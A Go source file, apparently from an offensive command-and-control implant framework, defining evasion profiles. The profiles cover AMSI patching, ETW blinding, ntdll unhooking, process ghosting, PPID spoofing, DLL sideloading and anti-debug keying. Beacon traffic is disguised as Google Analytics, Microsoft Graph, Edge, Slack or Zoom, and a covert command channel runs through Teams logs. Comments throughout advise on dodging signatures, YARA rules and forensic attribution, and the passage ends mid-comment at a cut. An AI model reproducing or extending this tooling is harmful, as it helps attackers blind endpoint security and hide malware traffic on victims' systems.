package evasion

import (
	"fmt"
	"sort"
)

// Built-in profiles form a ladder from "do nothing" to "everything the framework
// knows", so an operator can pick a posture by name instead of hand-writing JSON.
// Higher tiers strictly add behaviour to lower ones.
var builtins = map[string]*Profile{
	"minimal": {
		Name: "minimal",
		Desc: "No evasion — baseline for debugging and detection-rule authoring.",
	},
	"standard": {
		Name: "standard",
		Desc: "Portable disguise only: argv scrub + transient buffer scrubbing.",
		Disguise: DisguiseConfig{
			ScrubArgv: true,
		},
		Runtime: RuntimeConfig{
			ScrubTransientBuffers: true,
		},
		Network: NetworkConfig{
			TLSHello:  "chrome",
			PollMinMs: 5000,
			PollMaxMs: 30000,
		},
	},
	"stealth": {
		Name: "stealth",
		Desc: "Disguise + environmental keying + telemetry blinding (BOF-staged).",
		Disguise: DisguiseConfig{
			ProcessName:  "systemd-udevd",
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: "/bin/sh",
		},
		Telemetry: TelemetryConfig{
			PatchAMSI:   true,
			BlindETW:    true,
			UnhookNtdll: true,
		},
		Runtime: RuntimeConfig{
			SleepObfuscation:      true,
			ScrubTransientBuffers: true,
		},
		Keying: KeyingConfig{
			MinCPUs:         2,
			MinMemoryMB:     2048,
			AbortIfDebugged: true,
		},
		Network: NetworkConfig{
			UserAgent:   ChromeUA,
			TLSHello:    "chrome",
			TLSMimicSNI: "www.google-analytics.com",
			PollURL:     "https://www.google-analytics.com/g/collect",
			Endpoints:   []string{"/g/collect", "/gtm.js", "/analytics.js"},
			PollMinMs:   15000,
			PollMaxMs:   90000,
			LongPoll:    true,
			Gatekeeper:  true,
			CoverSite:   "static",
			Obfs:        true,
			// NO custom headers: a GA4 collect beacon sends none of its own. The
			// payload carries everything in the query string, and the mimicry
			// defaults already match what a browser's fetch() to that endpoint
			// looks like. Adding anything would make this LESS like GA, not more.
		},
	},
	"stealth-max": {
		Name: "stealth-max",
		Desc: "All techniques including Windows launch-time BOFs (Ghosting/PPID/sideload).",
		Launch: LaunchConfig{
			ProcessGhosting:      true,
			PPIDSpoof:            true,
			PPIDSpoofTarget:      "explorer.exe",
			DLLSideload:          true,
			BlockNonMSSignedDLLs: true,
		},
		Disguise: DisguiseConfig{
			ProcessName:  "systemd-udevd",
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: "/bin/sh",
		},
		Telemetry: TelemetryConfig{
			PatchAMSI:   true,
			BlindETW:    true,
			UnhookNtdll: true,
		},
		Runtime: RuntimeConfig{
			SleepObfuscation:      true,
			ThreadlessInject:      true,
			ScrubTransientBuffers: true,
		},
		Keying: KeyingConfig{
			MinCPUs:         2,
			MinMemoryMB:     4096,
			AbortIfDebugged: true,
		},
		Network: NetworkConfig{
			UserAgent:   ChromeUA,
			TLSHello:    "chrome",
			TLSMimicSNI: "clients.l.google.com",
			PollURL:     "https://clients.l.google.com/rpc",
			Endpoints:   []string{"/rpc", "/generate_204", "/gen_204"},
			PollMinMs:   60000,
			PollMaxMs:   300000,
			LongPoll:    true,
			Gatekeeper:  true,
			CoverSite:   "static",
			Obfs:        true,
		},
	},
	"teams-stealth": {
		Name: "teams-stealth",
		Desc: "Windows posture using Microsoft Teams' local log as a covert command channel (zero inbound receive traffic) alongside telemetry blinding; results return over the mesh.",
		Disguise: DisguiseConfig{
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: `C:\Windows\System32\kernel32.dll`,
		},
		Telemetry: TelemetryConfig{
			PatchAMSI:   true,
			BlindETW:    true,
			UnhookNtdll: true,
		},
		Runtime: RuntimeConfig{
			SleepObfuscation:      true,
			ScrubTransientBuffers: true,
		},
		Keying: KeyingConfig{
			MinCPUs:         2,
			MinMemoryMB:     4096,
			AbortIfDebugged: true,
		},
		Network: NetworkConfig{
			// No PollURL: the primary command input is the Teams local log, not
			// HTTPS polling. The mesh remains the response transport. Obfs hardens
			// the mesh wire; TeamsPollMs enables the covert reader (2s local poll).
			TLSHello:    "chrome",
			Obfs:        true,
			TeamsPollMs: 2000,
		},
	},

	// Cover-identity profiles. These are LATERAL siblings of "stealth" (same
	// telemetry/keying/runtime posture), NOT rungs on the strict ladder above —
	// each swaps in a distinct enterprise-application network identity (UA / TLS
	// mimic / poll host / endpoints) so the beacon blends with a specific product's
	// normal traffic. They mirror the on-disk dropper disguises in
	// pkg/loaderpack (teams/onedrive/edge/slack/zoom), so an operator can pick one
	// cover story end-to-end. HONESTY: the network identity is real shaping (see
	// RestGaps — applied via `rascal -profile`/`kitgen generate --profile`), but a
	// name like "onedrive-stealth" does NOT mean the traffic is cryptographically
	// indistinguishable from OneDrive — it mimics host/UA/timing, not the product's
	// full protocol. "chrome" cover is already served by the "stealth" profile.
	"onedrive-stealth": {
		Name: "onedrive-stealth",
		Desc: "Windows cover mimicking OneDrive / Microsoft Graph sync traffic (graph.microsoft.com) with telemetry blinding.",
		Disguise: DisguiseConfig{
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: `C:\Windows\System32\kernel32.dll`,
		},
		Telemetry: TelemetryConfig{PatchAMSI: true, BlindETW: true, UnhookNtdll: true},
		Runtime:   RuntimeConfig{SleepObfuscation: true, ScrubTransientBuffers: true},
		Keying:    KeyingConfig{MinCPUs: 2, MinMemoryMB: 4096, AbortIfDebugged: true},
		Network: NetworkConfig{
			// OneDrive's sync client UA is not a browser (uaFamily=="" → no JA3/UA
			// coherence lint); pair with the Edge (Chromium) hello, Microsoft's own.
			UserAgent:   "Microsoft SkyDriveSync 23.226.1103.0002 ship; Windows NT 10.0 (19045)",
			TLSHello:    "edge",
			TLSMimicSNI: "graph.microsoft.com",
			PollURL:     "https://graph.microsoft.com/v1.0/me/drive/root/delta",
			Endpoints:   []string{"/v1.0/me/drive/root/delta", "/v1.0/me/drive/recent", "/v1.0/drives"},
			PollMinMs:   30000,
			PollMaxMs:   180000,
			LongPoll:    true,
			Gatekeeper:  true,
			CoverSite:   "static",
			Obfs:        true,
			// Microsoft Graph DOCUMENTS these two optional request headers, which
			// is why this profile is the one that carries custom headers at all:
			//   client-request-id         a GUID the caller generates per request
			//   return-client-request-id  asks Graph to echo it back
			// The GUID uses the {{uuid}} placeholder so it is fresh on EVERY
			// request (pkg/polling expandHeaderValue). A fixed GUID here would be
			// a perfect cross-host, cross-time correlator — strictly worse than
			// omitting the header.
			Headers: map[string]string{
				"Accept":                   "application/json",
				"client-request-id":        "{{uuid}}",
				"return-client-request-id": "true",
			},
			// DELIBERATELY ABSENT: Authorization: Bearer <token>. Real Graph
			// traffic always carries one, but a baked fake is a static signature
			// AND produces a 401 pattern no real sync client has.
		},
	},
	"edge-stealth": {
		Name: "edge-stealth",
		Desc: "Windows cover mimicking Microsoft Edge update/telemetry traffic (edge.microsoft.com) with telemetry blinding.",
		Disguise: DisguiseConfig{
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: `C:\Windows\System32\kernel32.dll`,
		},
		Telemetry: TelemetryConfig{PatchAMSI: true, BlindETW: true, UnhookNtdll: true},
		Runtime:   RuntimeConfig{SleepObfuscation: true, ScrubTransientBuffers: true},
		Keying:    KeyingConfig{MinCPUs: 2, MinMemoryMB: 4096, AbortIfDebugged: true},
		Network: NetworkConfig{
			UserAgent:   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0",
			TLSHello:    "edge",
			TLSMimicSNI: "edge.microsoft.com",
			PollURL:     "https://edge.microsoft.com/edgeupdate/admin",
			Endpoints:   []string{"/edgeupdate/admin", "/update/api", "/telemetry/vortex"},
			PollMinMs:   30000,
			PollMaxMs:   180000,
			LongPoll:    true,
			Gatekeeper:  true,
			CoverSite:   "static",
			Obfs:        true,
			// NO custom headers. Edge's updater speaks the Omaha protocol, whose
			// request headers are not something this project can cite with
			// confidence — and an invented header is a signature rather than a
			// disguise. The mimicry defaults still produce a coherent Edge-family
			// request (the UA is Edge and tls_hello is "edge").
		},
	},
	"slack-stealth": {
		Name: "slack-stealth",
		Desc: "Cover mimicking the Slack desktop (Electron) client's traffic (slack.com) with telemetry blinding.",
		Disguise: DisguiseConfig{
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: `C:\Windows\System32\kernel32.dll`,
		},
		Telemetry: TelemetryConfig{PatchAMSI: true, BlindETW: true, UnhookNtdll: true},
		Runtime:   RuntimeConfig{SleepObfuscation: true, ScrubTransientBuffers: true},
		Keying:    KeyingConfig{MinCPUs: 2, MinMemoryMB: 4096, AbortIfDebugged: true},
		Network: NetworkConfig{
			// Slack desktop is Electron/Chromium → "chrome" family, coherent with a
			// Chrome hello.
			UserAgent:   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Slack/4.36.140 Chrome/124.0.6367.243 Electron/30.0.6 Safari/537.36",
			TLSHello:    "chrome",
			TLSMimicSNI: "slack.com",
			PollURL:     "https://slack.com/api/apps.connections.open",
			Endpoints:   []string{"/api/apps.connections.open", "/api/conversations.list", "/api/users.info"},
			PollMinMs:   20000,
			PollMaxMs:   120000,
			LongPoll:    true,
			Gatekeeper:  true,
			CoverSite:   "static",
			Obfs:        true,
			// Only what Slack's own Web API documents. Its methods return JSON,
			// so a client that asks for anything else is the anomaly.
			Headers: map[string]string{
				"Accept": "application/json",
			},
			// DELIBERATELY ABSENT, because a plausible-looking guess here is
			// worse than nothing:
			//   X-Slack-Req-Id  — a RESPONSE header Slack sends BACK. Putting it
			//                     on a request is backwards and would be a tell
			//                     of its own.
			//   Authorization: Bearer xoxb-… — required by the real API, and a
			//                     baked fake token is both a static signature and
			//                     a guaranteed 401 pattern.
		},
	},
	"zoom-stealth": {
		Name: "zoom-stealth",
		Desc: "Cover mimicking the Zoom client's traffic (zoom.us) with telemetry blinding.",
		Disguise: DisguiseConfig{
			ScrubArgv:    true,
			Timestomp:    true,
			TimestompRef: `C:\Windows\System32\kernel32.dll`,
		},
		Telemetry: TelemetryConfig{PatchAMSI: true, BlindETW: true, UnhookNtdll: true},
		Runtime:   RuntimeConfig{SleepObfuscation: true, ScrubTransientBuffers: true},
		Keying:    KeyingConfig{MinCPUs: 2, MinMemoryMB: 4096, AbortIfDebugged: true},
		Network: NetworkConfig{
			// Zoom's client UA is not a browser (uaFamily=="" → no coherence lint).
			UserAgent:   "Zoom/5.17.11.34827 (Windows 10; x64)",
			TLSHello:    "chrome",
			TLSMimicSNI: "zoom.us",
			PollURL:     "https://zoom.us/rest/monitor",
			Endpoints:   []string{"/rest/monitor", "/rc", "/wc/ping"},
			PollMinMs:   20000,
			PollMaxMs:   120000,
			LongPoll:    true,
			Gatekeeper:  true,
			CoverSite:   "static",
			Obfs:        true,
			// NO custom headers, on purpose. Zoom's client protocol is not
			// publicly documented, so anything specific here would be invention
			// — and an invented header is a signature, not a disguise. The
			// mimicry defaults (Accept/Accept-Language/Sec-Fetch-*) still apply.
		},
	},

	// Mesh-transport presets. They set only the transport and its listener:
	// every host-side section is left at its zero value, so they compose with
	// the posture of whichever profile the operator layers them on.
	"ratatoskr": {
		Name: "ratatoskr",
		Desc: "A node that reaches the mesh over the overlay transport (QUIC link listener, no persisted node key, no baked peering). Needs -psk and a meshalt build.",
		Network: NetworkConfig{
			Transport: "ovl",
			OvlListen: []string{"quic://0.0.0.0:0"},
			// DELIBERATELY ABSENT, both of them requirements and not oversights.
			// Do not "complete" this preset by filling either in:
			//   identity path   No key is written to disk. The node's overlay
			//                   address changes on every run, which costs nothing
			//                   here: peers are found through peering plus gossip,
			//                   not through a fixed address.
			//   OvlPeers        A peering URI records the operator's host and the
			//                   key pin of its endpoint, and a profile is baked
			//                   into the built artefact — a recovered sample would
			//                   then name the infrastructure. A deployed kit
			//                   fetches its peering from the project's encrypted
			//                   dead-drop cascade instead. -ovl-peer stays for
			//                   local testing and a hub's hub-to-hub links.
		},
	},
	"ratatoskr-hub": {
		Name: "ratatoskr-hub",
		Desc: "The operator-side endpoint: joins overlay nodes and plain TCP nodes into one mesh and terminates incoming peerings on tls/443. Needs -psk and a meshalt build.",
		Network: NetworkConfig{
			Transport: "ovl+tcp",
			// -tls-mimic is refused under both overlay transports, so the
			// listener itself is this posture's blending mechanism: a TLS
			// listener on 443, which peers dial as tls://host:443 with ?sni=<name>.
			// It is the zero-infrastructure default: it works with nothing in
			// front of it.
			//
			// NOT wss://. The overlay library can dial wss:// but refuses to
			// listen on it (src/core/link_wss.go: "WSS listener not supported,
			// use WS listener behind reverse proxy instead"), and a listener that
			// fails is fatal at startup, so a wss:// entry here is a rascal that
			// never starts.
			//
			// THE STRONGER POSTURE is what that error asks for: listen on ws://
			// (e.g. ws://127.0.0.1:8080) behind a reverse proxy that terminates
			// TLS — nginx, Caddy or a CDN — and have peers dial wss://. The
			// server side then presents an ordinary HTTPS stack rather than Go's
			// crypto/tls. It needs that proxy, so it is an operator deployment
			// and not something a preset can carry.
			//
			// RESIDUAL LIMIT, either way: the overlay dials tls:// and wss:// with
			// Go's own TLS stack, so the dialling node's ClientHello is Go-shaped
			// and fingerprintable. -tls-mimic cannot help, because it is refused
			// in both overlay modes.
			//
			// No OvlPeers, for the same reason as the "ratatoskr" preset.
			OvlListen: []string{"tls://0.0.0.0:443"},
		},
	},

	// Relay-transport presets. Like the overlay pair above they set only the
	// transport and its posture, so they compose with whichever profile the
	// operator layers them on.
	//
	// NO OTHER PRESET IN THIS TABLE CARRIES THIS TRANSPORT, and that is a
	// requirement rather than an accident: the technique has public signatures
	// (see RestGaps), and a "stealth"-named profile that silently enabled it
	// would make the whole preset ladder dishonest. Enabling it is always
	// something an operator did BY NAME. TestNoExistingPresetGainsRly iterates
	// every other builtin to hold that.
	"gjallarhorn-burst": {
		Name: "gjallarhorn-burst",
		Desc: "The delivered sibling: reaches the mesh over a relay allocation held only while a pairing is in flight, with the rendezvous riding the trusted-site channel. Needs -psk and a relayalt build.",
		Network: NetworkConfig{
			Transport: "rly",
			// BURST IS THE QUIET POSTURE, which is the opposite of the
			// intuition: the allocation exists only around the pairing it was
			// taken for, so there is no flat always-on flow to a conferencing
			// relay for anyone to notice. rly_idle_ms is left at the rascal's
			// own default — the window is a tuning question for the engagement,
			// not a property of this posture.
			RlyLifetime: "burst",
			// The trusted-site channel, because this sibling's whole point is
			// reaching a host that has no mesh path yet: the mesh channel needs
			// one already. It costs an out-of-band provisioning step on the
			// agent side, which RestGaps names.
			RlySignal: "site",
			// DELIBERATELY ABSENT, both of them requirements and not
			// oversights. Do not "complete" this preset by filling either in:
			//   rly_host     The relay front end's hostname is the strongest
			//                YARA material this feature produces, which is the
			//                whole reason the capability sits behind a build
			//                tag. A profile is baked into the built artefact
			//                (kitgen --profile), so a host written here would
			//                arrive in the string table of an UNTAGGED build
			//                too — exactly what the tag exists to prevent.
			//                Empty means the host the build was compiled with.
			//                Lint warns when it is set.
			//   work_hours   A burst does not need a window: it releases its
			//                allocation by itself, which is the thing a burst
			//                is for. And a baked window describes the
			//                OPERATOR's timezone, not the target's, so it is a
			//                launch-time decision (-work-hours) and never a
			//                preset's.
			//
			// NOT EXPRESSIBLE HERE, and named so its absence is not read as
			// one of the above: the narrow capset this sibling ships with. A
			// capset is a set of negative build tags chosen by kitgen, not a
			// profile field, so it belongs to the build and not to this table.
			// IT NOW HAS A HOME: pkg/rlysibling.Capset holds the choice
			// (`sleeper` — core and nothing gateable), its reasoning per
			// dropped group, and the kitgen recipe that applies it; the
			// package's own tests resolve the name against pkg/capset so the
			// two cannot drift, and RestGaps names it on the honesty surface.
		},
	},
	"gjallarhorn-hub": {
		Name: "gjallarhorn-hub",
		Desc: "The operator-side endpoint: holds a relay allocation continuously and joins relay nodes and plain TCP nodes into one mesh. Needs -psk and a relayalt build.",
		Network: NetworkConfig{
			Transport: "rly+tcp",
			// PERSISTENT IS THE LOUD ONE, and it is the right posture only
			// here. It registers and listens, so the relayed address is a
			// dialable mesh address — which is what makes this the endpoint a
			// burst sibling pairs with. The cost is a continuously held
			// allocation, and on an operator-controlled endpoint that cost is
			// nobody's exposure but the operator's.
			//
			// No rly_signal: the hub is reached by whichever channel the
			// sibling chose, and its own default (the mesh channel) is right
			// for the TCP leg it also carries.
			RlyLifetime: "persistent",
			// rly_anytime, AND IT IS NOT HERE TO SILENCE A LINT. -work-hours
			// is shared with the beacon's cadence schedule and defaults to
			// 08-20, so an operator who sets it for the beacon would otherwise
			// gate this endpoint's allocation on the beacon's office hours —
			// and a hub that is unreachable overnight cannot be paired with by
			// a sibling that fires overnight. The hub's availability and the
			// beacon's cadence are unrelated questions, so this one says so.
			// The rascal announces the bypass in its log.
			//
			// It is also the honest reading of where the exposure lands: a
			// continuously held allocation on an OPERATOR-controlled endpoint
			// is the operator's own risk, taken deliberately by choosing this
			// preset by name. On an agent the same posture with no window is a
			// smell, and Lint still warns about it there.
			RlyAnytime: true,
			// DELIBERATELY ABSENT, both requirements and not oversights, and
			// for ONE REASON EACH THAT DIFFERS FROM THE BURST PRESET'S:
			//   rly_host     Same artefact reason as gjallarhorn-burst — a
			//                baked relay hostname lands in an untagged build's
			//                string table through the profile. It applies to
			//                the hub as well, because the hub's profile is
			//                carried in the same preset link an operator
			//                pastes.
			//   work_hours   A persistent allocation is the one posture that
			//                WANTS a window, and Lint warns that this preset
			//                has none. That warning is correct and the window
			//                still does not belong here: it describes the
			//                operator's own working hours, so baking it would
			//                put the operator's timezone into every artefact
			//                built from this preset and would gate the hub on
			//                hours chosen by whoever wrote this table. Set it
			//                at launch with -work-hours, or accept the
			//                round-the-clock allocation with -rly-anytime.
			//                Either way the decision is made by the operator,
			//                in the open.
		},
	},
}

// Get returns a copy of the named built-in profile, or an error listing the
// available names. A copy is returned so callers may tweak it without mutating
// the shared template.
func Get(name string) (*Profile, error) {
	p, ok := builtins[name]
	if !ok {
		return nil, fmt.Errorf("unknown evasion profile %q (available: %v)", name, Names())
	}
	clone := *p
	// Deep-copy the network slice/map fields so callers can mutate the returned
	// profile without corrupting the shared builtin template.
	clone.Network = cloneNetwork(clone.Network)
	return &clone, nil
}

// Names lists the built-in profile names, sorted.
func Names() []string {
	names := make([]string, 0, len(builtins))
	for n := range builtins {
		names = append(names, n)
	}
	sort.Strings(names)
	return names
}

// RestGaps reports which enabled knobs in the profile are NOT satisfiable by the
// portable Go implant on the given GOOS and therefore require an operator-staged
// BOF (or are only partially implemented). This is the honesty surface: the
// framework never claims a technique is active when it is a documented gap.
//
// goos is normally runtime.GOOS; passed in so callers/tests can query per-target.
func (p *Profile) RestGaps(goos string) []string {
	var gaps []string
	windows := goos == "windows"
	linux := goos == "linux"

	// Launch-time Windows techniques: BOF/loader only, never portable Go.
	if p.Launch.ProcessGhosting {
		gaps = append(gaps, "launch.process_ghosting: Windows loader BOF only")
	}
	if p.Launch.PPIDSpoof {
		gaps = append(gaps, "launch.ppid_spoof: Windows loader BOF only")
	}
	if p.Launch.DLLSideload {
		gaps = append(gaps, "launch.dll_sideload: requires signed host binary + BOF staging")
	}
	if p.Launch.BlockNonMSSignedDLLs {
		if windows {
			// This used to be a declarative tick box. It is now applied for
			// real by pkg/evasion/launch.go, so the gap it reports changed
			// from "nothing reads this" to the consequences of it working.
			if p.Launch.BlockDLLsAuditOnly {
				gaps = append(gaps, "launch.block_non_ms_signed_dlls: AUDIT ONLY — "+
					"AuditMicrosoftSignedOnly is set, so NOTHING is blocked; the kernel only "+
					"logs what would have been. Use this first, then turn the audit flag off")
			} else {
				gaps = append(gaps, "launch.block_non_ms_signed_dlls: applied in-process "+
					"(SetProcessMitigationPolicy / ProcessSignaturePolicy) and IRREVERSIBLE for "+
					"the process lifetime. It blocks an EDR's user-mode DLL — and equally blocks "+
					"any non-Microsoft-signed library THIS framework later tries to load into "+
					"the same process (the intercept capture lib is exactly that shape). An "+
					"image-load refusal in a process that set its own signature policy is also "+
					"a short, specific detection")
			}
		} else {
			gaps = append(gaps, "launch.block_non_ms_signed_dlls: N/A on "+goos+
				" — image-load signature enforcement is a Windows kernel policy with no POSIX "+
				"equivalent, so this knob has no effect on this target")
		}
	}

	if p.Launch.PhantomDLLHollow {
		if windows {
			mode := p.Launch.PhantomDLLMode
			if mode == "" {
				mode = "probe"
			}
			gaps = append(gaps, "launch.phantom_dll_hollow: records INTENT only — the technique "+
				"is performed on demand by bof-src/phantom (mode "+mode+"), never at startup. "+
				"DETONATED on Windows 11 ARM64 26200 under x64 emulation: VirtualQuery reported "+
				"Type=MEM_IMAGE Protect=0x20 and the host DLL's on-disk hash was unchanged. Not "+
				"yet run on a NATIVE x64 host, and the mapping is still NOT linked into the PEB "+
				"loader lists, which is itself an artifact. The host DLL's machine type must "+
				"match the process — on a mixed-architecture host the System32 search can find "+
				"nothing and a host DLL has to be named explicitly")
			if mode == "map" {
				gaps = append(gaps, "launch.phantom_dll_mode=map: leaves the two artifacts the "+
					"technique exists to avoid — an NtProtect on IMAGE memory after mapping, and "+
					"one private copy-on-write page inside a shared image mapping. Use txf to "+
					"avoid both, at the cost of needing a writable copy of a signed DLL")
			}
			if mode == "txf" {
				gaps = append(gaps, "launch.phantom_dll_mode=txf: needs a WRITE handle to the "+
					"host DLL, which System32 does not grant an unprivileged user — copy a "+
					"signed DLL somewhere writable first. TxF is also deprecated and a future "+
					"Windows may remove or restrict it")
			}
		} else {
			gaps = append(gaps, "launch.phantom_dll_hollow: N/A on "+goos+
				" — SEC_IMAGE sections and NTFS transactions are Windows constructs")
		}
	}

	// Disguise: process name + argv scrub are implemented natively on Linux
	// (prctl PR_SET_NAME + argv rewrite) and macOS (argv rewrite — the KERN_PROCARGS2
	// view reflects live argv memory, mac-3). Elsewhere they degrade to a BOF.
	if (p.Disguise.ProcessName != "" || p.Disguise.ScrubArgv) && !linux && goos != "darwin" {
		gaps = append(gaps, "disguise.process_name/scrub_argv: implemented on Linux+macOS only (Windows=PEB ProcessParameters BOF)")
	}

	// Telemetry blinding targets Windows user-land sensors (AMSI/ETW/ntdll),
	// delivered as in-process Armory BOFs. On Linux and macOS those interfaces DO
	// NOT EXIST, so enabling these knobs is a no-op on the target — the honest
	// report says so and names the platform-native audit surface that would have
	// to be handled instead (and is not, today). Never claim active where absent.
	if p.Telemetry.PatchAMSI {
		if windows {
			gaps = append(gaps, "telemetry.patch_amsi: Armory BOF (bofs/amsi-patch) — neuters AmsiScanBuffer in-process")
		} else {
			gaps = append(gaps, "telemetry.patch_amsi: N/A on "+goos+" — AMSI is a Windows-only interface; this knob has no effect on this target")
		}
	}
	if p.Telemetry.BlindETW {
		switch goos {
		case "windows":
			gaps = append(gaps, "telemetry.blind_etw: Armory BOF (bofs/etw-blind) — patches EtwEventWrite to suppress providers")
		case "linux":
			gaps = append(gaps, "telemetry.blind_etw: N/A on linux — ETW does not exist; the Linux audit pipeline (auditd, or laurel if deployed) is untouched by this knob and needs a separate technique — not implemented")
		case "darwin":
			gaps = append(gaps, "telemetry.blind_etw: N/A on macOS — ETW does not exist; Apple Unified Logging (os_log) / EndpointSecurity would need a different technique — not implemented")
		default:
			gaps = append(gaps, "telemetry.blind_etw: N/A on "+goos+" — ETW is Windows-only; no effect on this target")
		}
	}
	if p.Telemetry.UnhookNtdll {
		if windows {
			gaps = append(gaps, "telemetry.unhook_ntdll: Windows in-process BOF only — restores clean ntdll .text from disk")
		} else {
			gaps = append(gaps, "telemetry.unhook_ntdll: N/A on "+goos+" — ntdll is a Windows artifact; there are no user-land ntdll hooks to restore on this target")
		}
	}

	// Runtime posture.
	if p.Runtime.SleepObfuscation {
		if windows {
			gaps = append(gaps, "runtime.sleep_obfuscation: Windows/x64 BOF (bof-src/sleepmask, embedded at pkg/bof/sleepmaskbof, Ekko-style RW→RC4→timer-sleep→RX on a timer-queue worker while the caller parks). HONEST SCOPE: the BOF masks ONLY the region it is pointed at (or, in self-test mode, one it allocates) — the Go runtime image, goroutine stacks, and heap stay RX-mapped and are NOT encrypted (a pure-Go implant cannot self-encrypt from within its own runtime); the full Ekko RtlCaptureContext/NtContinue thread-stack ROP chain is a further rest-gap. This is a per-region mask, not a full-process sleep-mask. NOT auto-invoked by setting the flag — the operator runs it via the `sleepmask` command")
		} else {
			gaps = append(gaps, "runtime.sleep_obfuscation: N/A on "+goos+" — the sleep-mask is a Windows x64 BOF (timer-queue ROP + VirtualProtect + SystemFunction032); no equivalent on this target")
		}
	}
	if p.Runtime.ThreadlessInject {
		gaps = append(gaps, "runtime.threadless_inject: Armory BOF (bofs/threadless-exec)")
	}
	if p.Runtime.ScrubTransientBuffers {
		gaps = append(gaps, "runtime.scrub_transient_buffers: REAL + portable — the polling client zeroes decrypted task/result []byte plaintext after use (pkg/polling ScrubBuffers). Honest limit: only []byte buffers are wiped; derived Go strings are immutable/GC-managed, so a prior GC copy may persist (residency-window reduction, not a guarantee)")
	}
	if p.Runtime.ProxyModuleLoads {
		if windows {
			gaps = append(gaps, "runtime.proxy_module_loads: Windows/x64 only, BOF/loader-backed — routes a sensitive call (LoadLibrary* by default; NtProtect/NtAlloc) through a thread-pool `jmp`-trampoline so the ETW-TI stack walk sees ntdll!TppWorkerThread, not the implant. Delivered by bof-src/proxyload (fully parametrizable module!func + the syscheck NtProtect path) and the loader/sc `-d:proxyLoad` shellcode path (clean-stack RX flip for the pool_direct technique). NOT done by pure Go: a Go implant cannot proxy its own runtime calls from within the runtime. HONEST SCOPE: the trampoline stub still lives in RX (just not on the stack at the detection moment); a private-RX memory scan can still find it, and a tail-jmp call cannot recover a return value (NtAlloc's base), so those stay in the BOF. Setting the flag records intent for the build; it does not self-proxy")
		} else {
			gaps = append(gaps, "runtime.proxy_module_loads: N/A on "+goos+" — ETW Threat Intelligence stack tracing is a Windows-only sensor; there is nothing to proxy away on this target, so the knob has no effect")
		}
	}

	// Keying: require_domain_joined has a platform-dependent contract worth
	// surfacing — authoritative on Windows, positive-only best-effort on Linux,
	// and unimplemented (skipped, never fail-closed) elsewhere.
	if p.Keying.RequireDomainJoined {
		switch goos {
		case "windows":
			gaps = append(gaps, "keying.require_domain_joined: AUTHORITATIVE on Windows (NetGetJoinInformation → NetSetupDomainName); a non-joined host aborts before any beacon")
		case "linux":
			gaps = append(gaps, "keying.require_domain_joined: best-effort POSITIVE-ONLY on Linux — detects realm/SSSD (/etc/sssd/sssd.conf), Kerberos default_realm (/etc/krb5.conf) or Samba security=ads. It confirms membership but cannot disprove it (a low-priv process may not read the join config), so an undetected host is SKIPPED, not blocked — pair with require_domain_suffix / require_ip_cidr for a hard Linux lock")
		default:
			gaps = append(gaps, "keying.require_domain_joined: N/A on "+goos+" — domain-join membership is not read on this platform (macOS AD binding needs dsconfigad/dscl, a process-spawn IOC not emitted); the check is skipped, never fail-closed")
		}
	}

	// Network shaping: the flag-backed knobs (poll URL/intervals/endpoints/
	// long-poll, tls-mimic, gatekeeper, cover-site, obfs) ARE emitted by
	// NetworkConfig.RascalFlags and applied by the rascal at launch. The HTTP
	// identity knobs below are applied when the beacon is launched with
	// `rascal -profile <file.yaml>` OR baked at build with
	// `kitgen generate --profile <file.yaml>` (ADV-6) — no longer advisory. The
	// only residual is that they are NOT emitted by RascalFlags() (there is no
	// decomposed per-knob flag; they travel in the profile). UA / tls_hello /
	// headers are additionally hot-reloadable to a running agent via SIGHUP on
	// Unix. The reports below name that delivery path so the operator knows
	// exactly how the knob becomes live.
	if p.Network.UserAgent != "" {
		gaps = append(gaps, "network.user_agent: applied via `rascal -profile <file.yaml>` or `kitgen generate --profile` (overrides transport.ChromeUserAgent + mimicry.go headers); NOT emitted by RascalFlags(); hot-reloadable via SIGHUP on Unix")
	}
	if p.Network.TLSHello != "" {
		gaps = append(gaps, "network.tls_hello: applied via `rascal -profile <file.yaml>` or `kitgen generate --profile` (selects the uTLS ClientHello in pkg/transport/uroundtrip.go instead of the pinned HelloChrome); unrecognized value falls back to Chrome; hot-reloadable via SIGHUP on Unix")
	}
	if len(p.Network.Headers) > 0 {
		gaps = append(gaps, "network.headers: applied via `rascal -profile <file.yaml>` or `kitgen generate --profile` (merged over the mimicry.go browser headers); NOT emitted by RascalFlags(); hot-reloadable via SIGHUP on Unix. Values support the per-request placeholders {{uuid}}, {{hex:N}} and {{ts}}, expanded on EVERY request — a fixed unique-looking value (GUID, token, key) is a worse IOC than the header being absent, because every beacon in the estate would then send the same one forever; the linter warns on it")
	}
	if p.Network.TeamsPollMs > 0 {
		if windows {
			gaps = append(gaps, "network.teams_poll: rascal reads Teams' local log (flag-backed, active on Windows) — but the operator must still provision the covert channel out-of-band: a Teams chat bound via `teams-setup` and a delegated Graph token ($LOTS_TOKEN) for `teams-inject`. Without an injected message there is nothing to read.")
		} else {
			gaps = append(gaps, "network.teams_poll: N/A on "+goos+" — the Teams desktop client caches messages under Windows paths (%LOCALAPPDATA%/%APPDATA%); the reader finds no log and disables itself on this target")
		}
	}
	if isOverlayTransport(p.Network.Transport) {
		gaps = append(gaps, "network.transport: REAL by either route — RascalFlags() renders it as -transport/-ovl-*, and `rascal -profile <file.yaml>` (or a kitgen-baked profile) fills each of those flags not given on the command line; an explicit flag overrides that flag and nothing else. An explicit -transport overrides the profile's transport; the profile's ovl_* settings still apply when the resulting transport is an overlay mode, and are dropped when it is classic. The file is validated on its own terms whatever the command line says: an unknown transport, or ovl_* lists beside its own classic transport, is fatal with a \"profile:\" error, as fatal as the same mistake on the command line. An explicit -transport is checked before the profile is read; the profile's own value is checked once the profile is loaded, still before any network activity. It needs a binary built with -tags meshalt (an untagged build cannot start it) and the mesh PSK (-psk), and is refused alongside -tls-mimic. Not hot-reloadable: a SIGHUP re-read leaves the running transport as it started")
	}
	// The relay transport's honesty surface, in two entries: the exposure and
	// the measurement scope, then the delivered sibling's per-OS cost. Both
	// fire for either relay mode, because both facts are properties of the
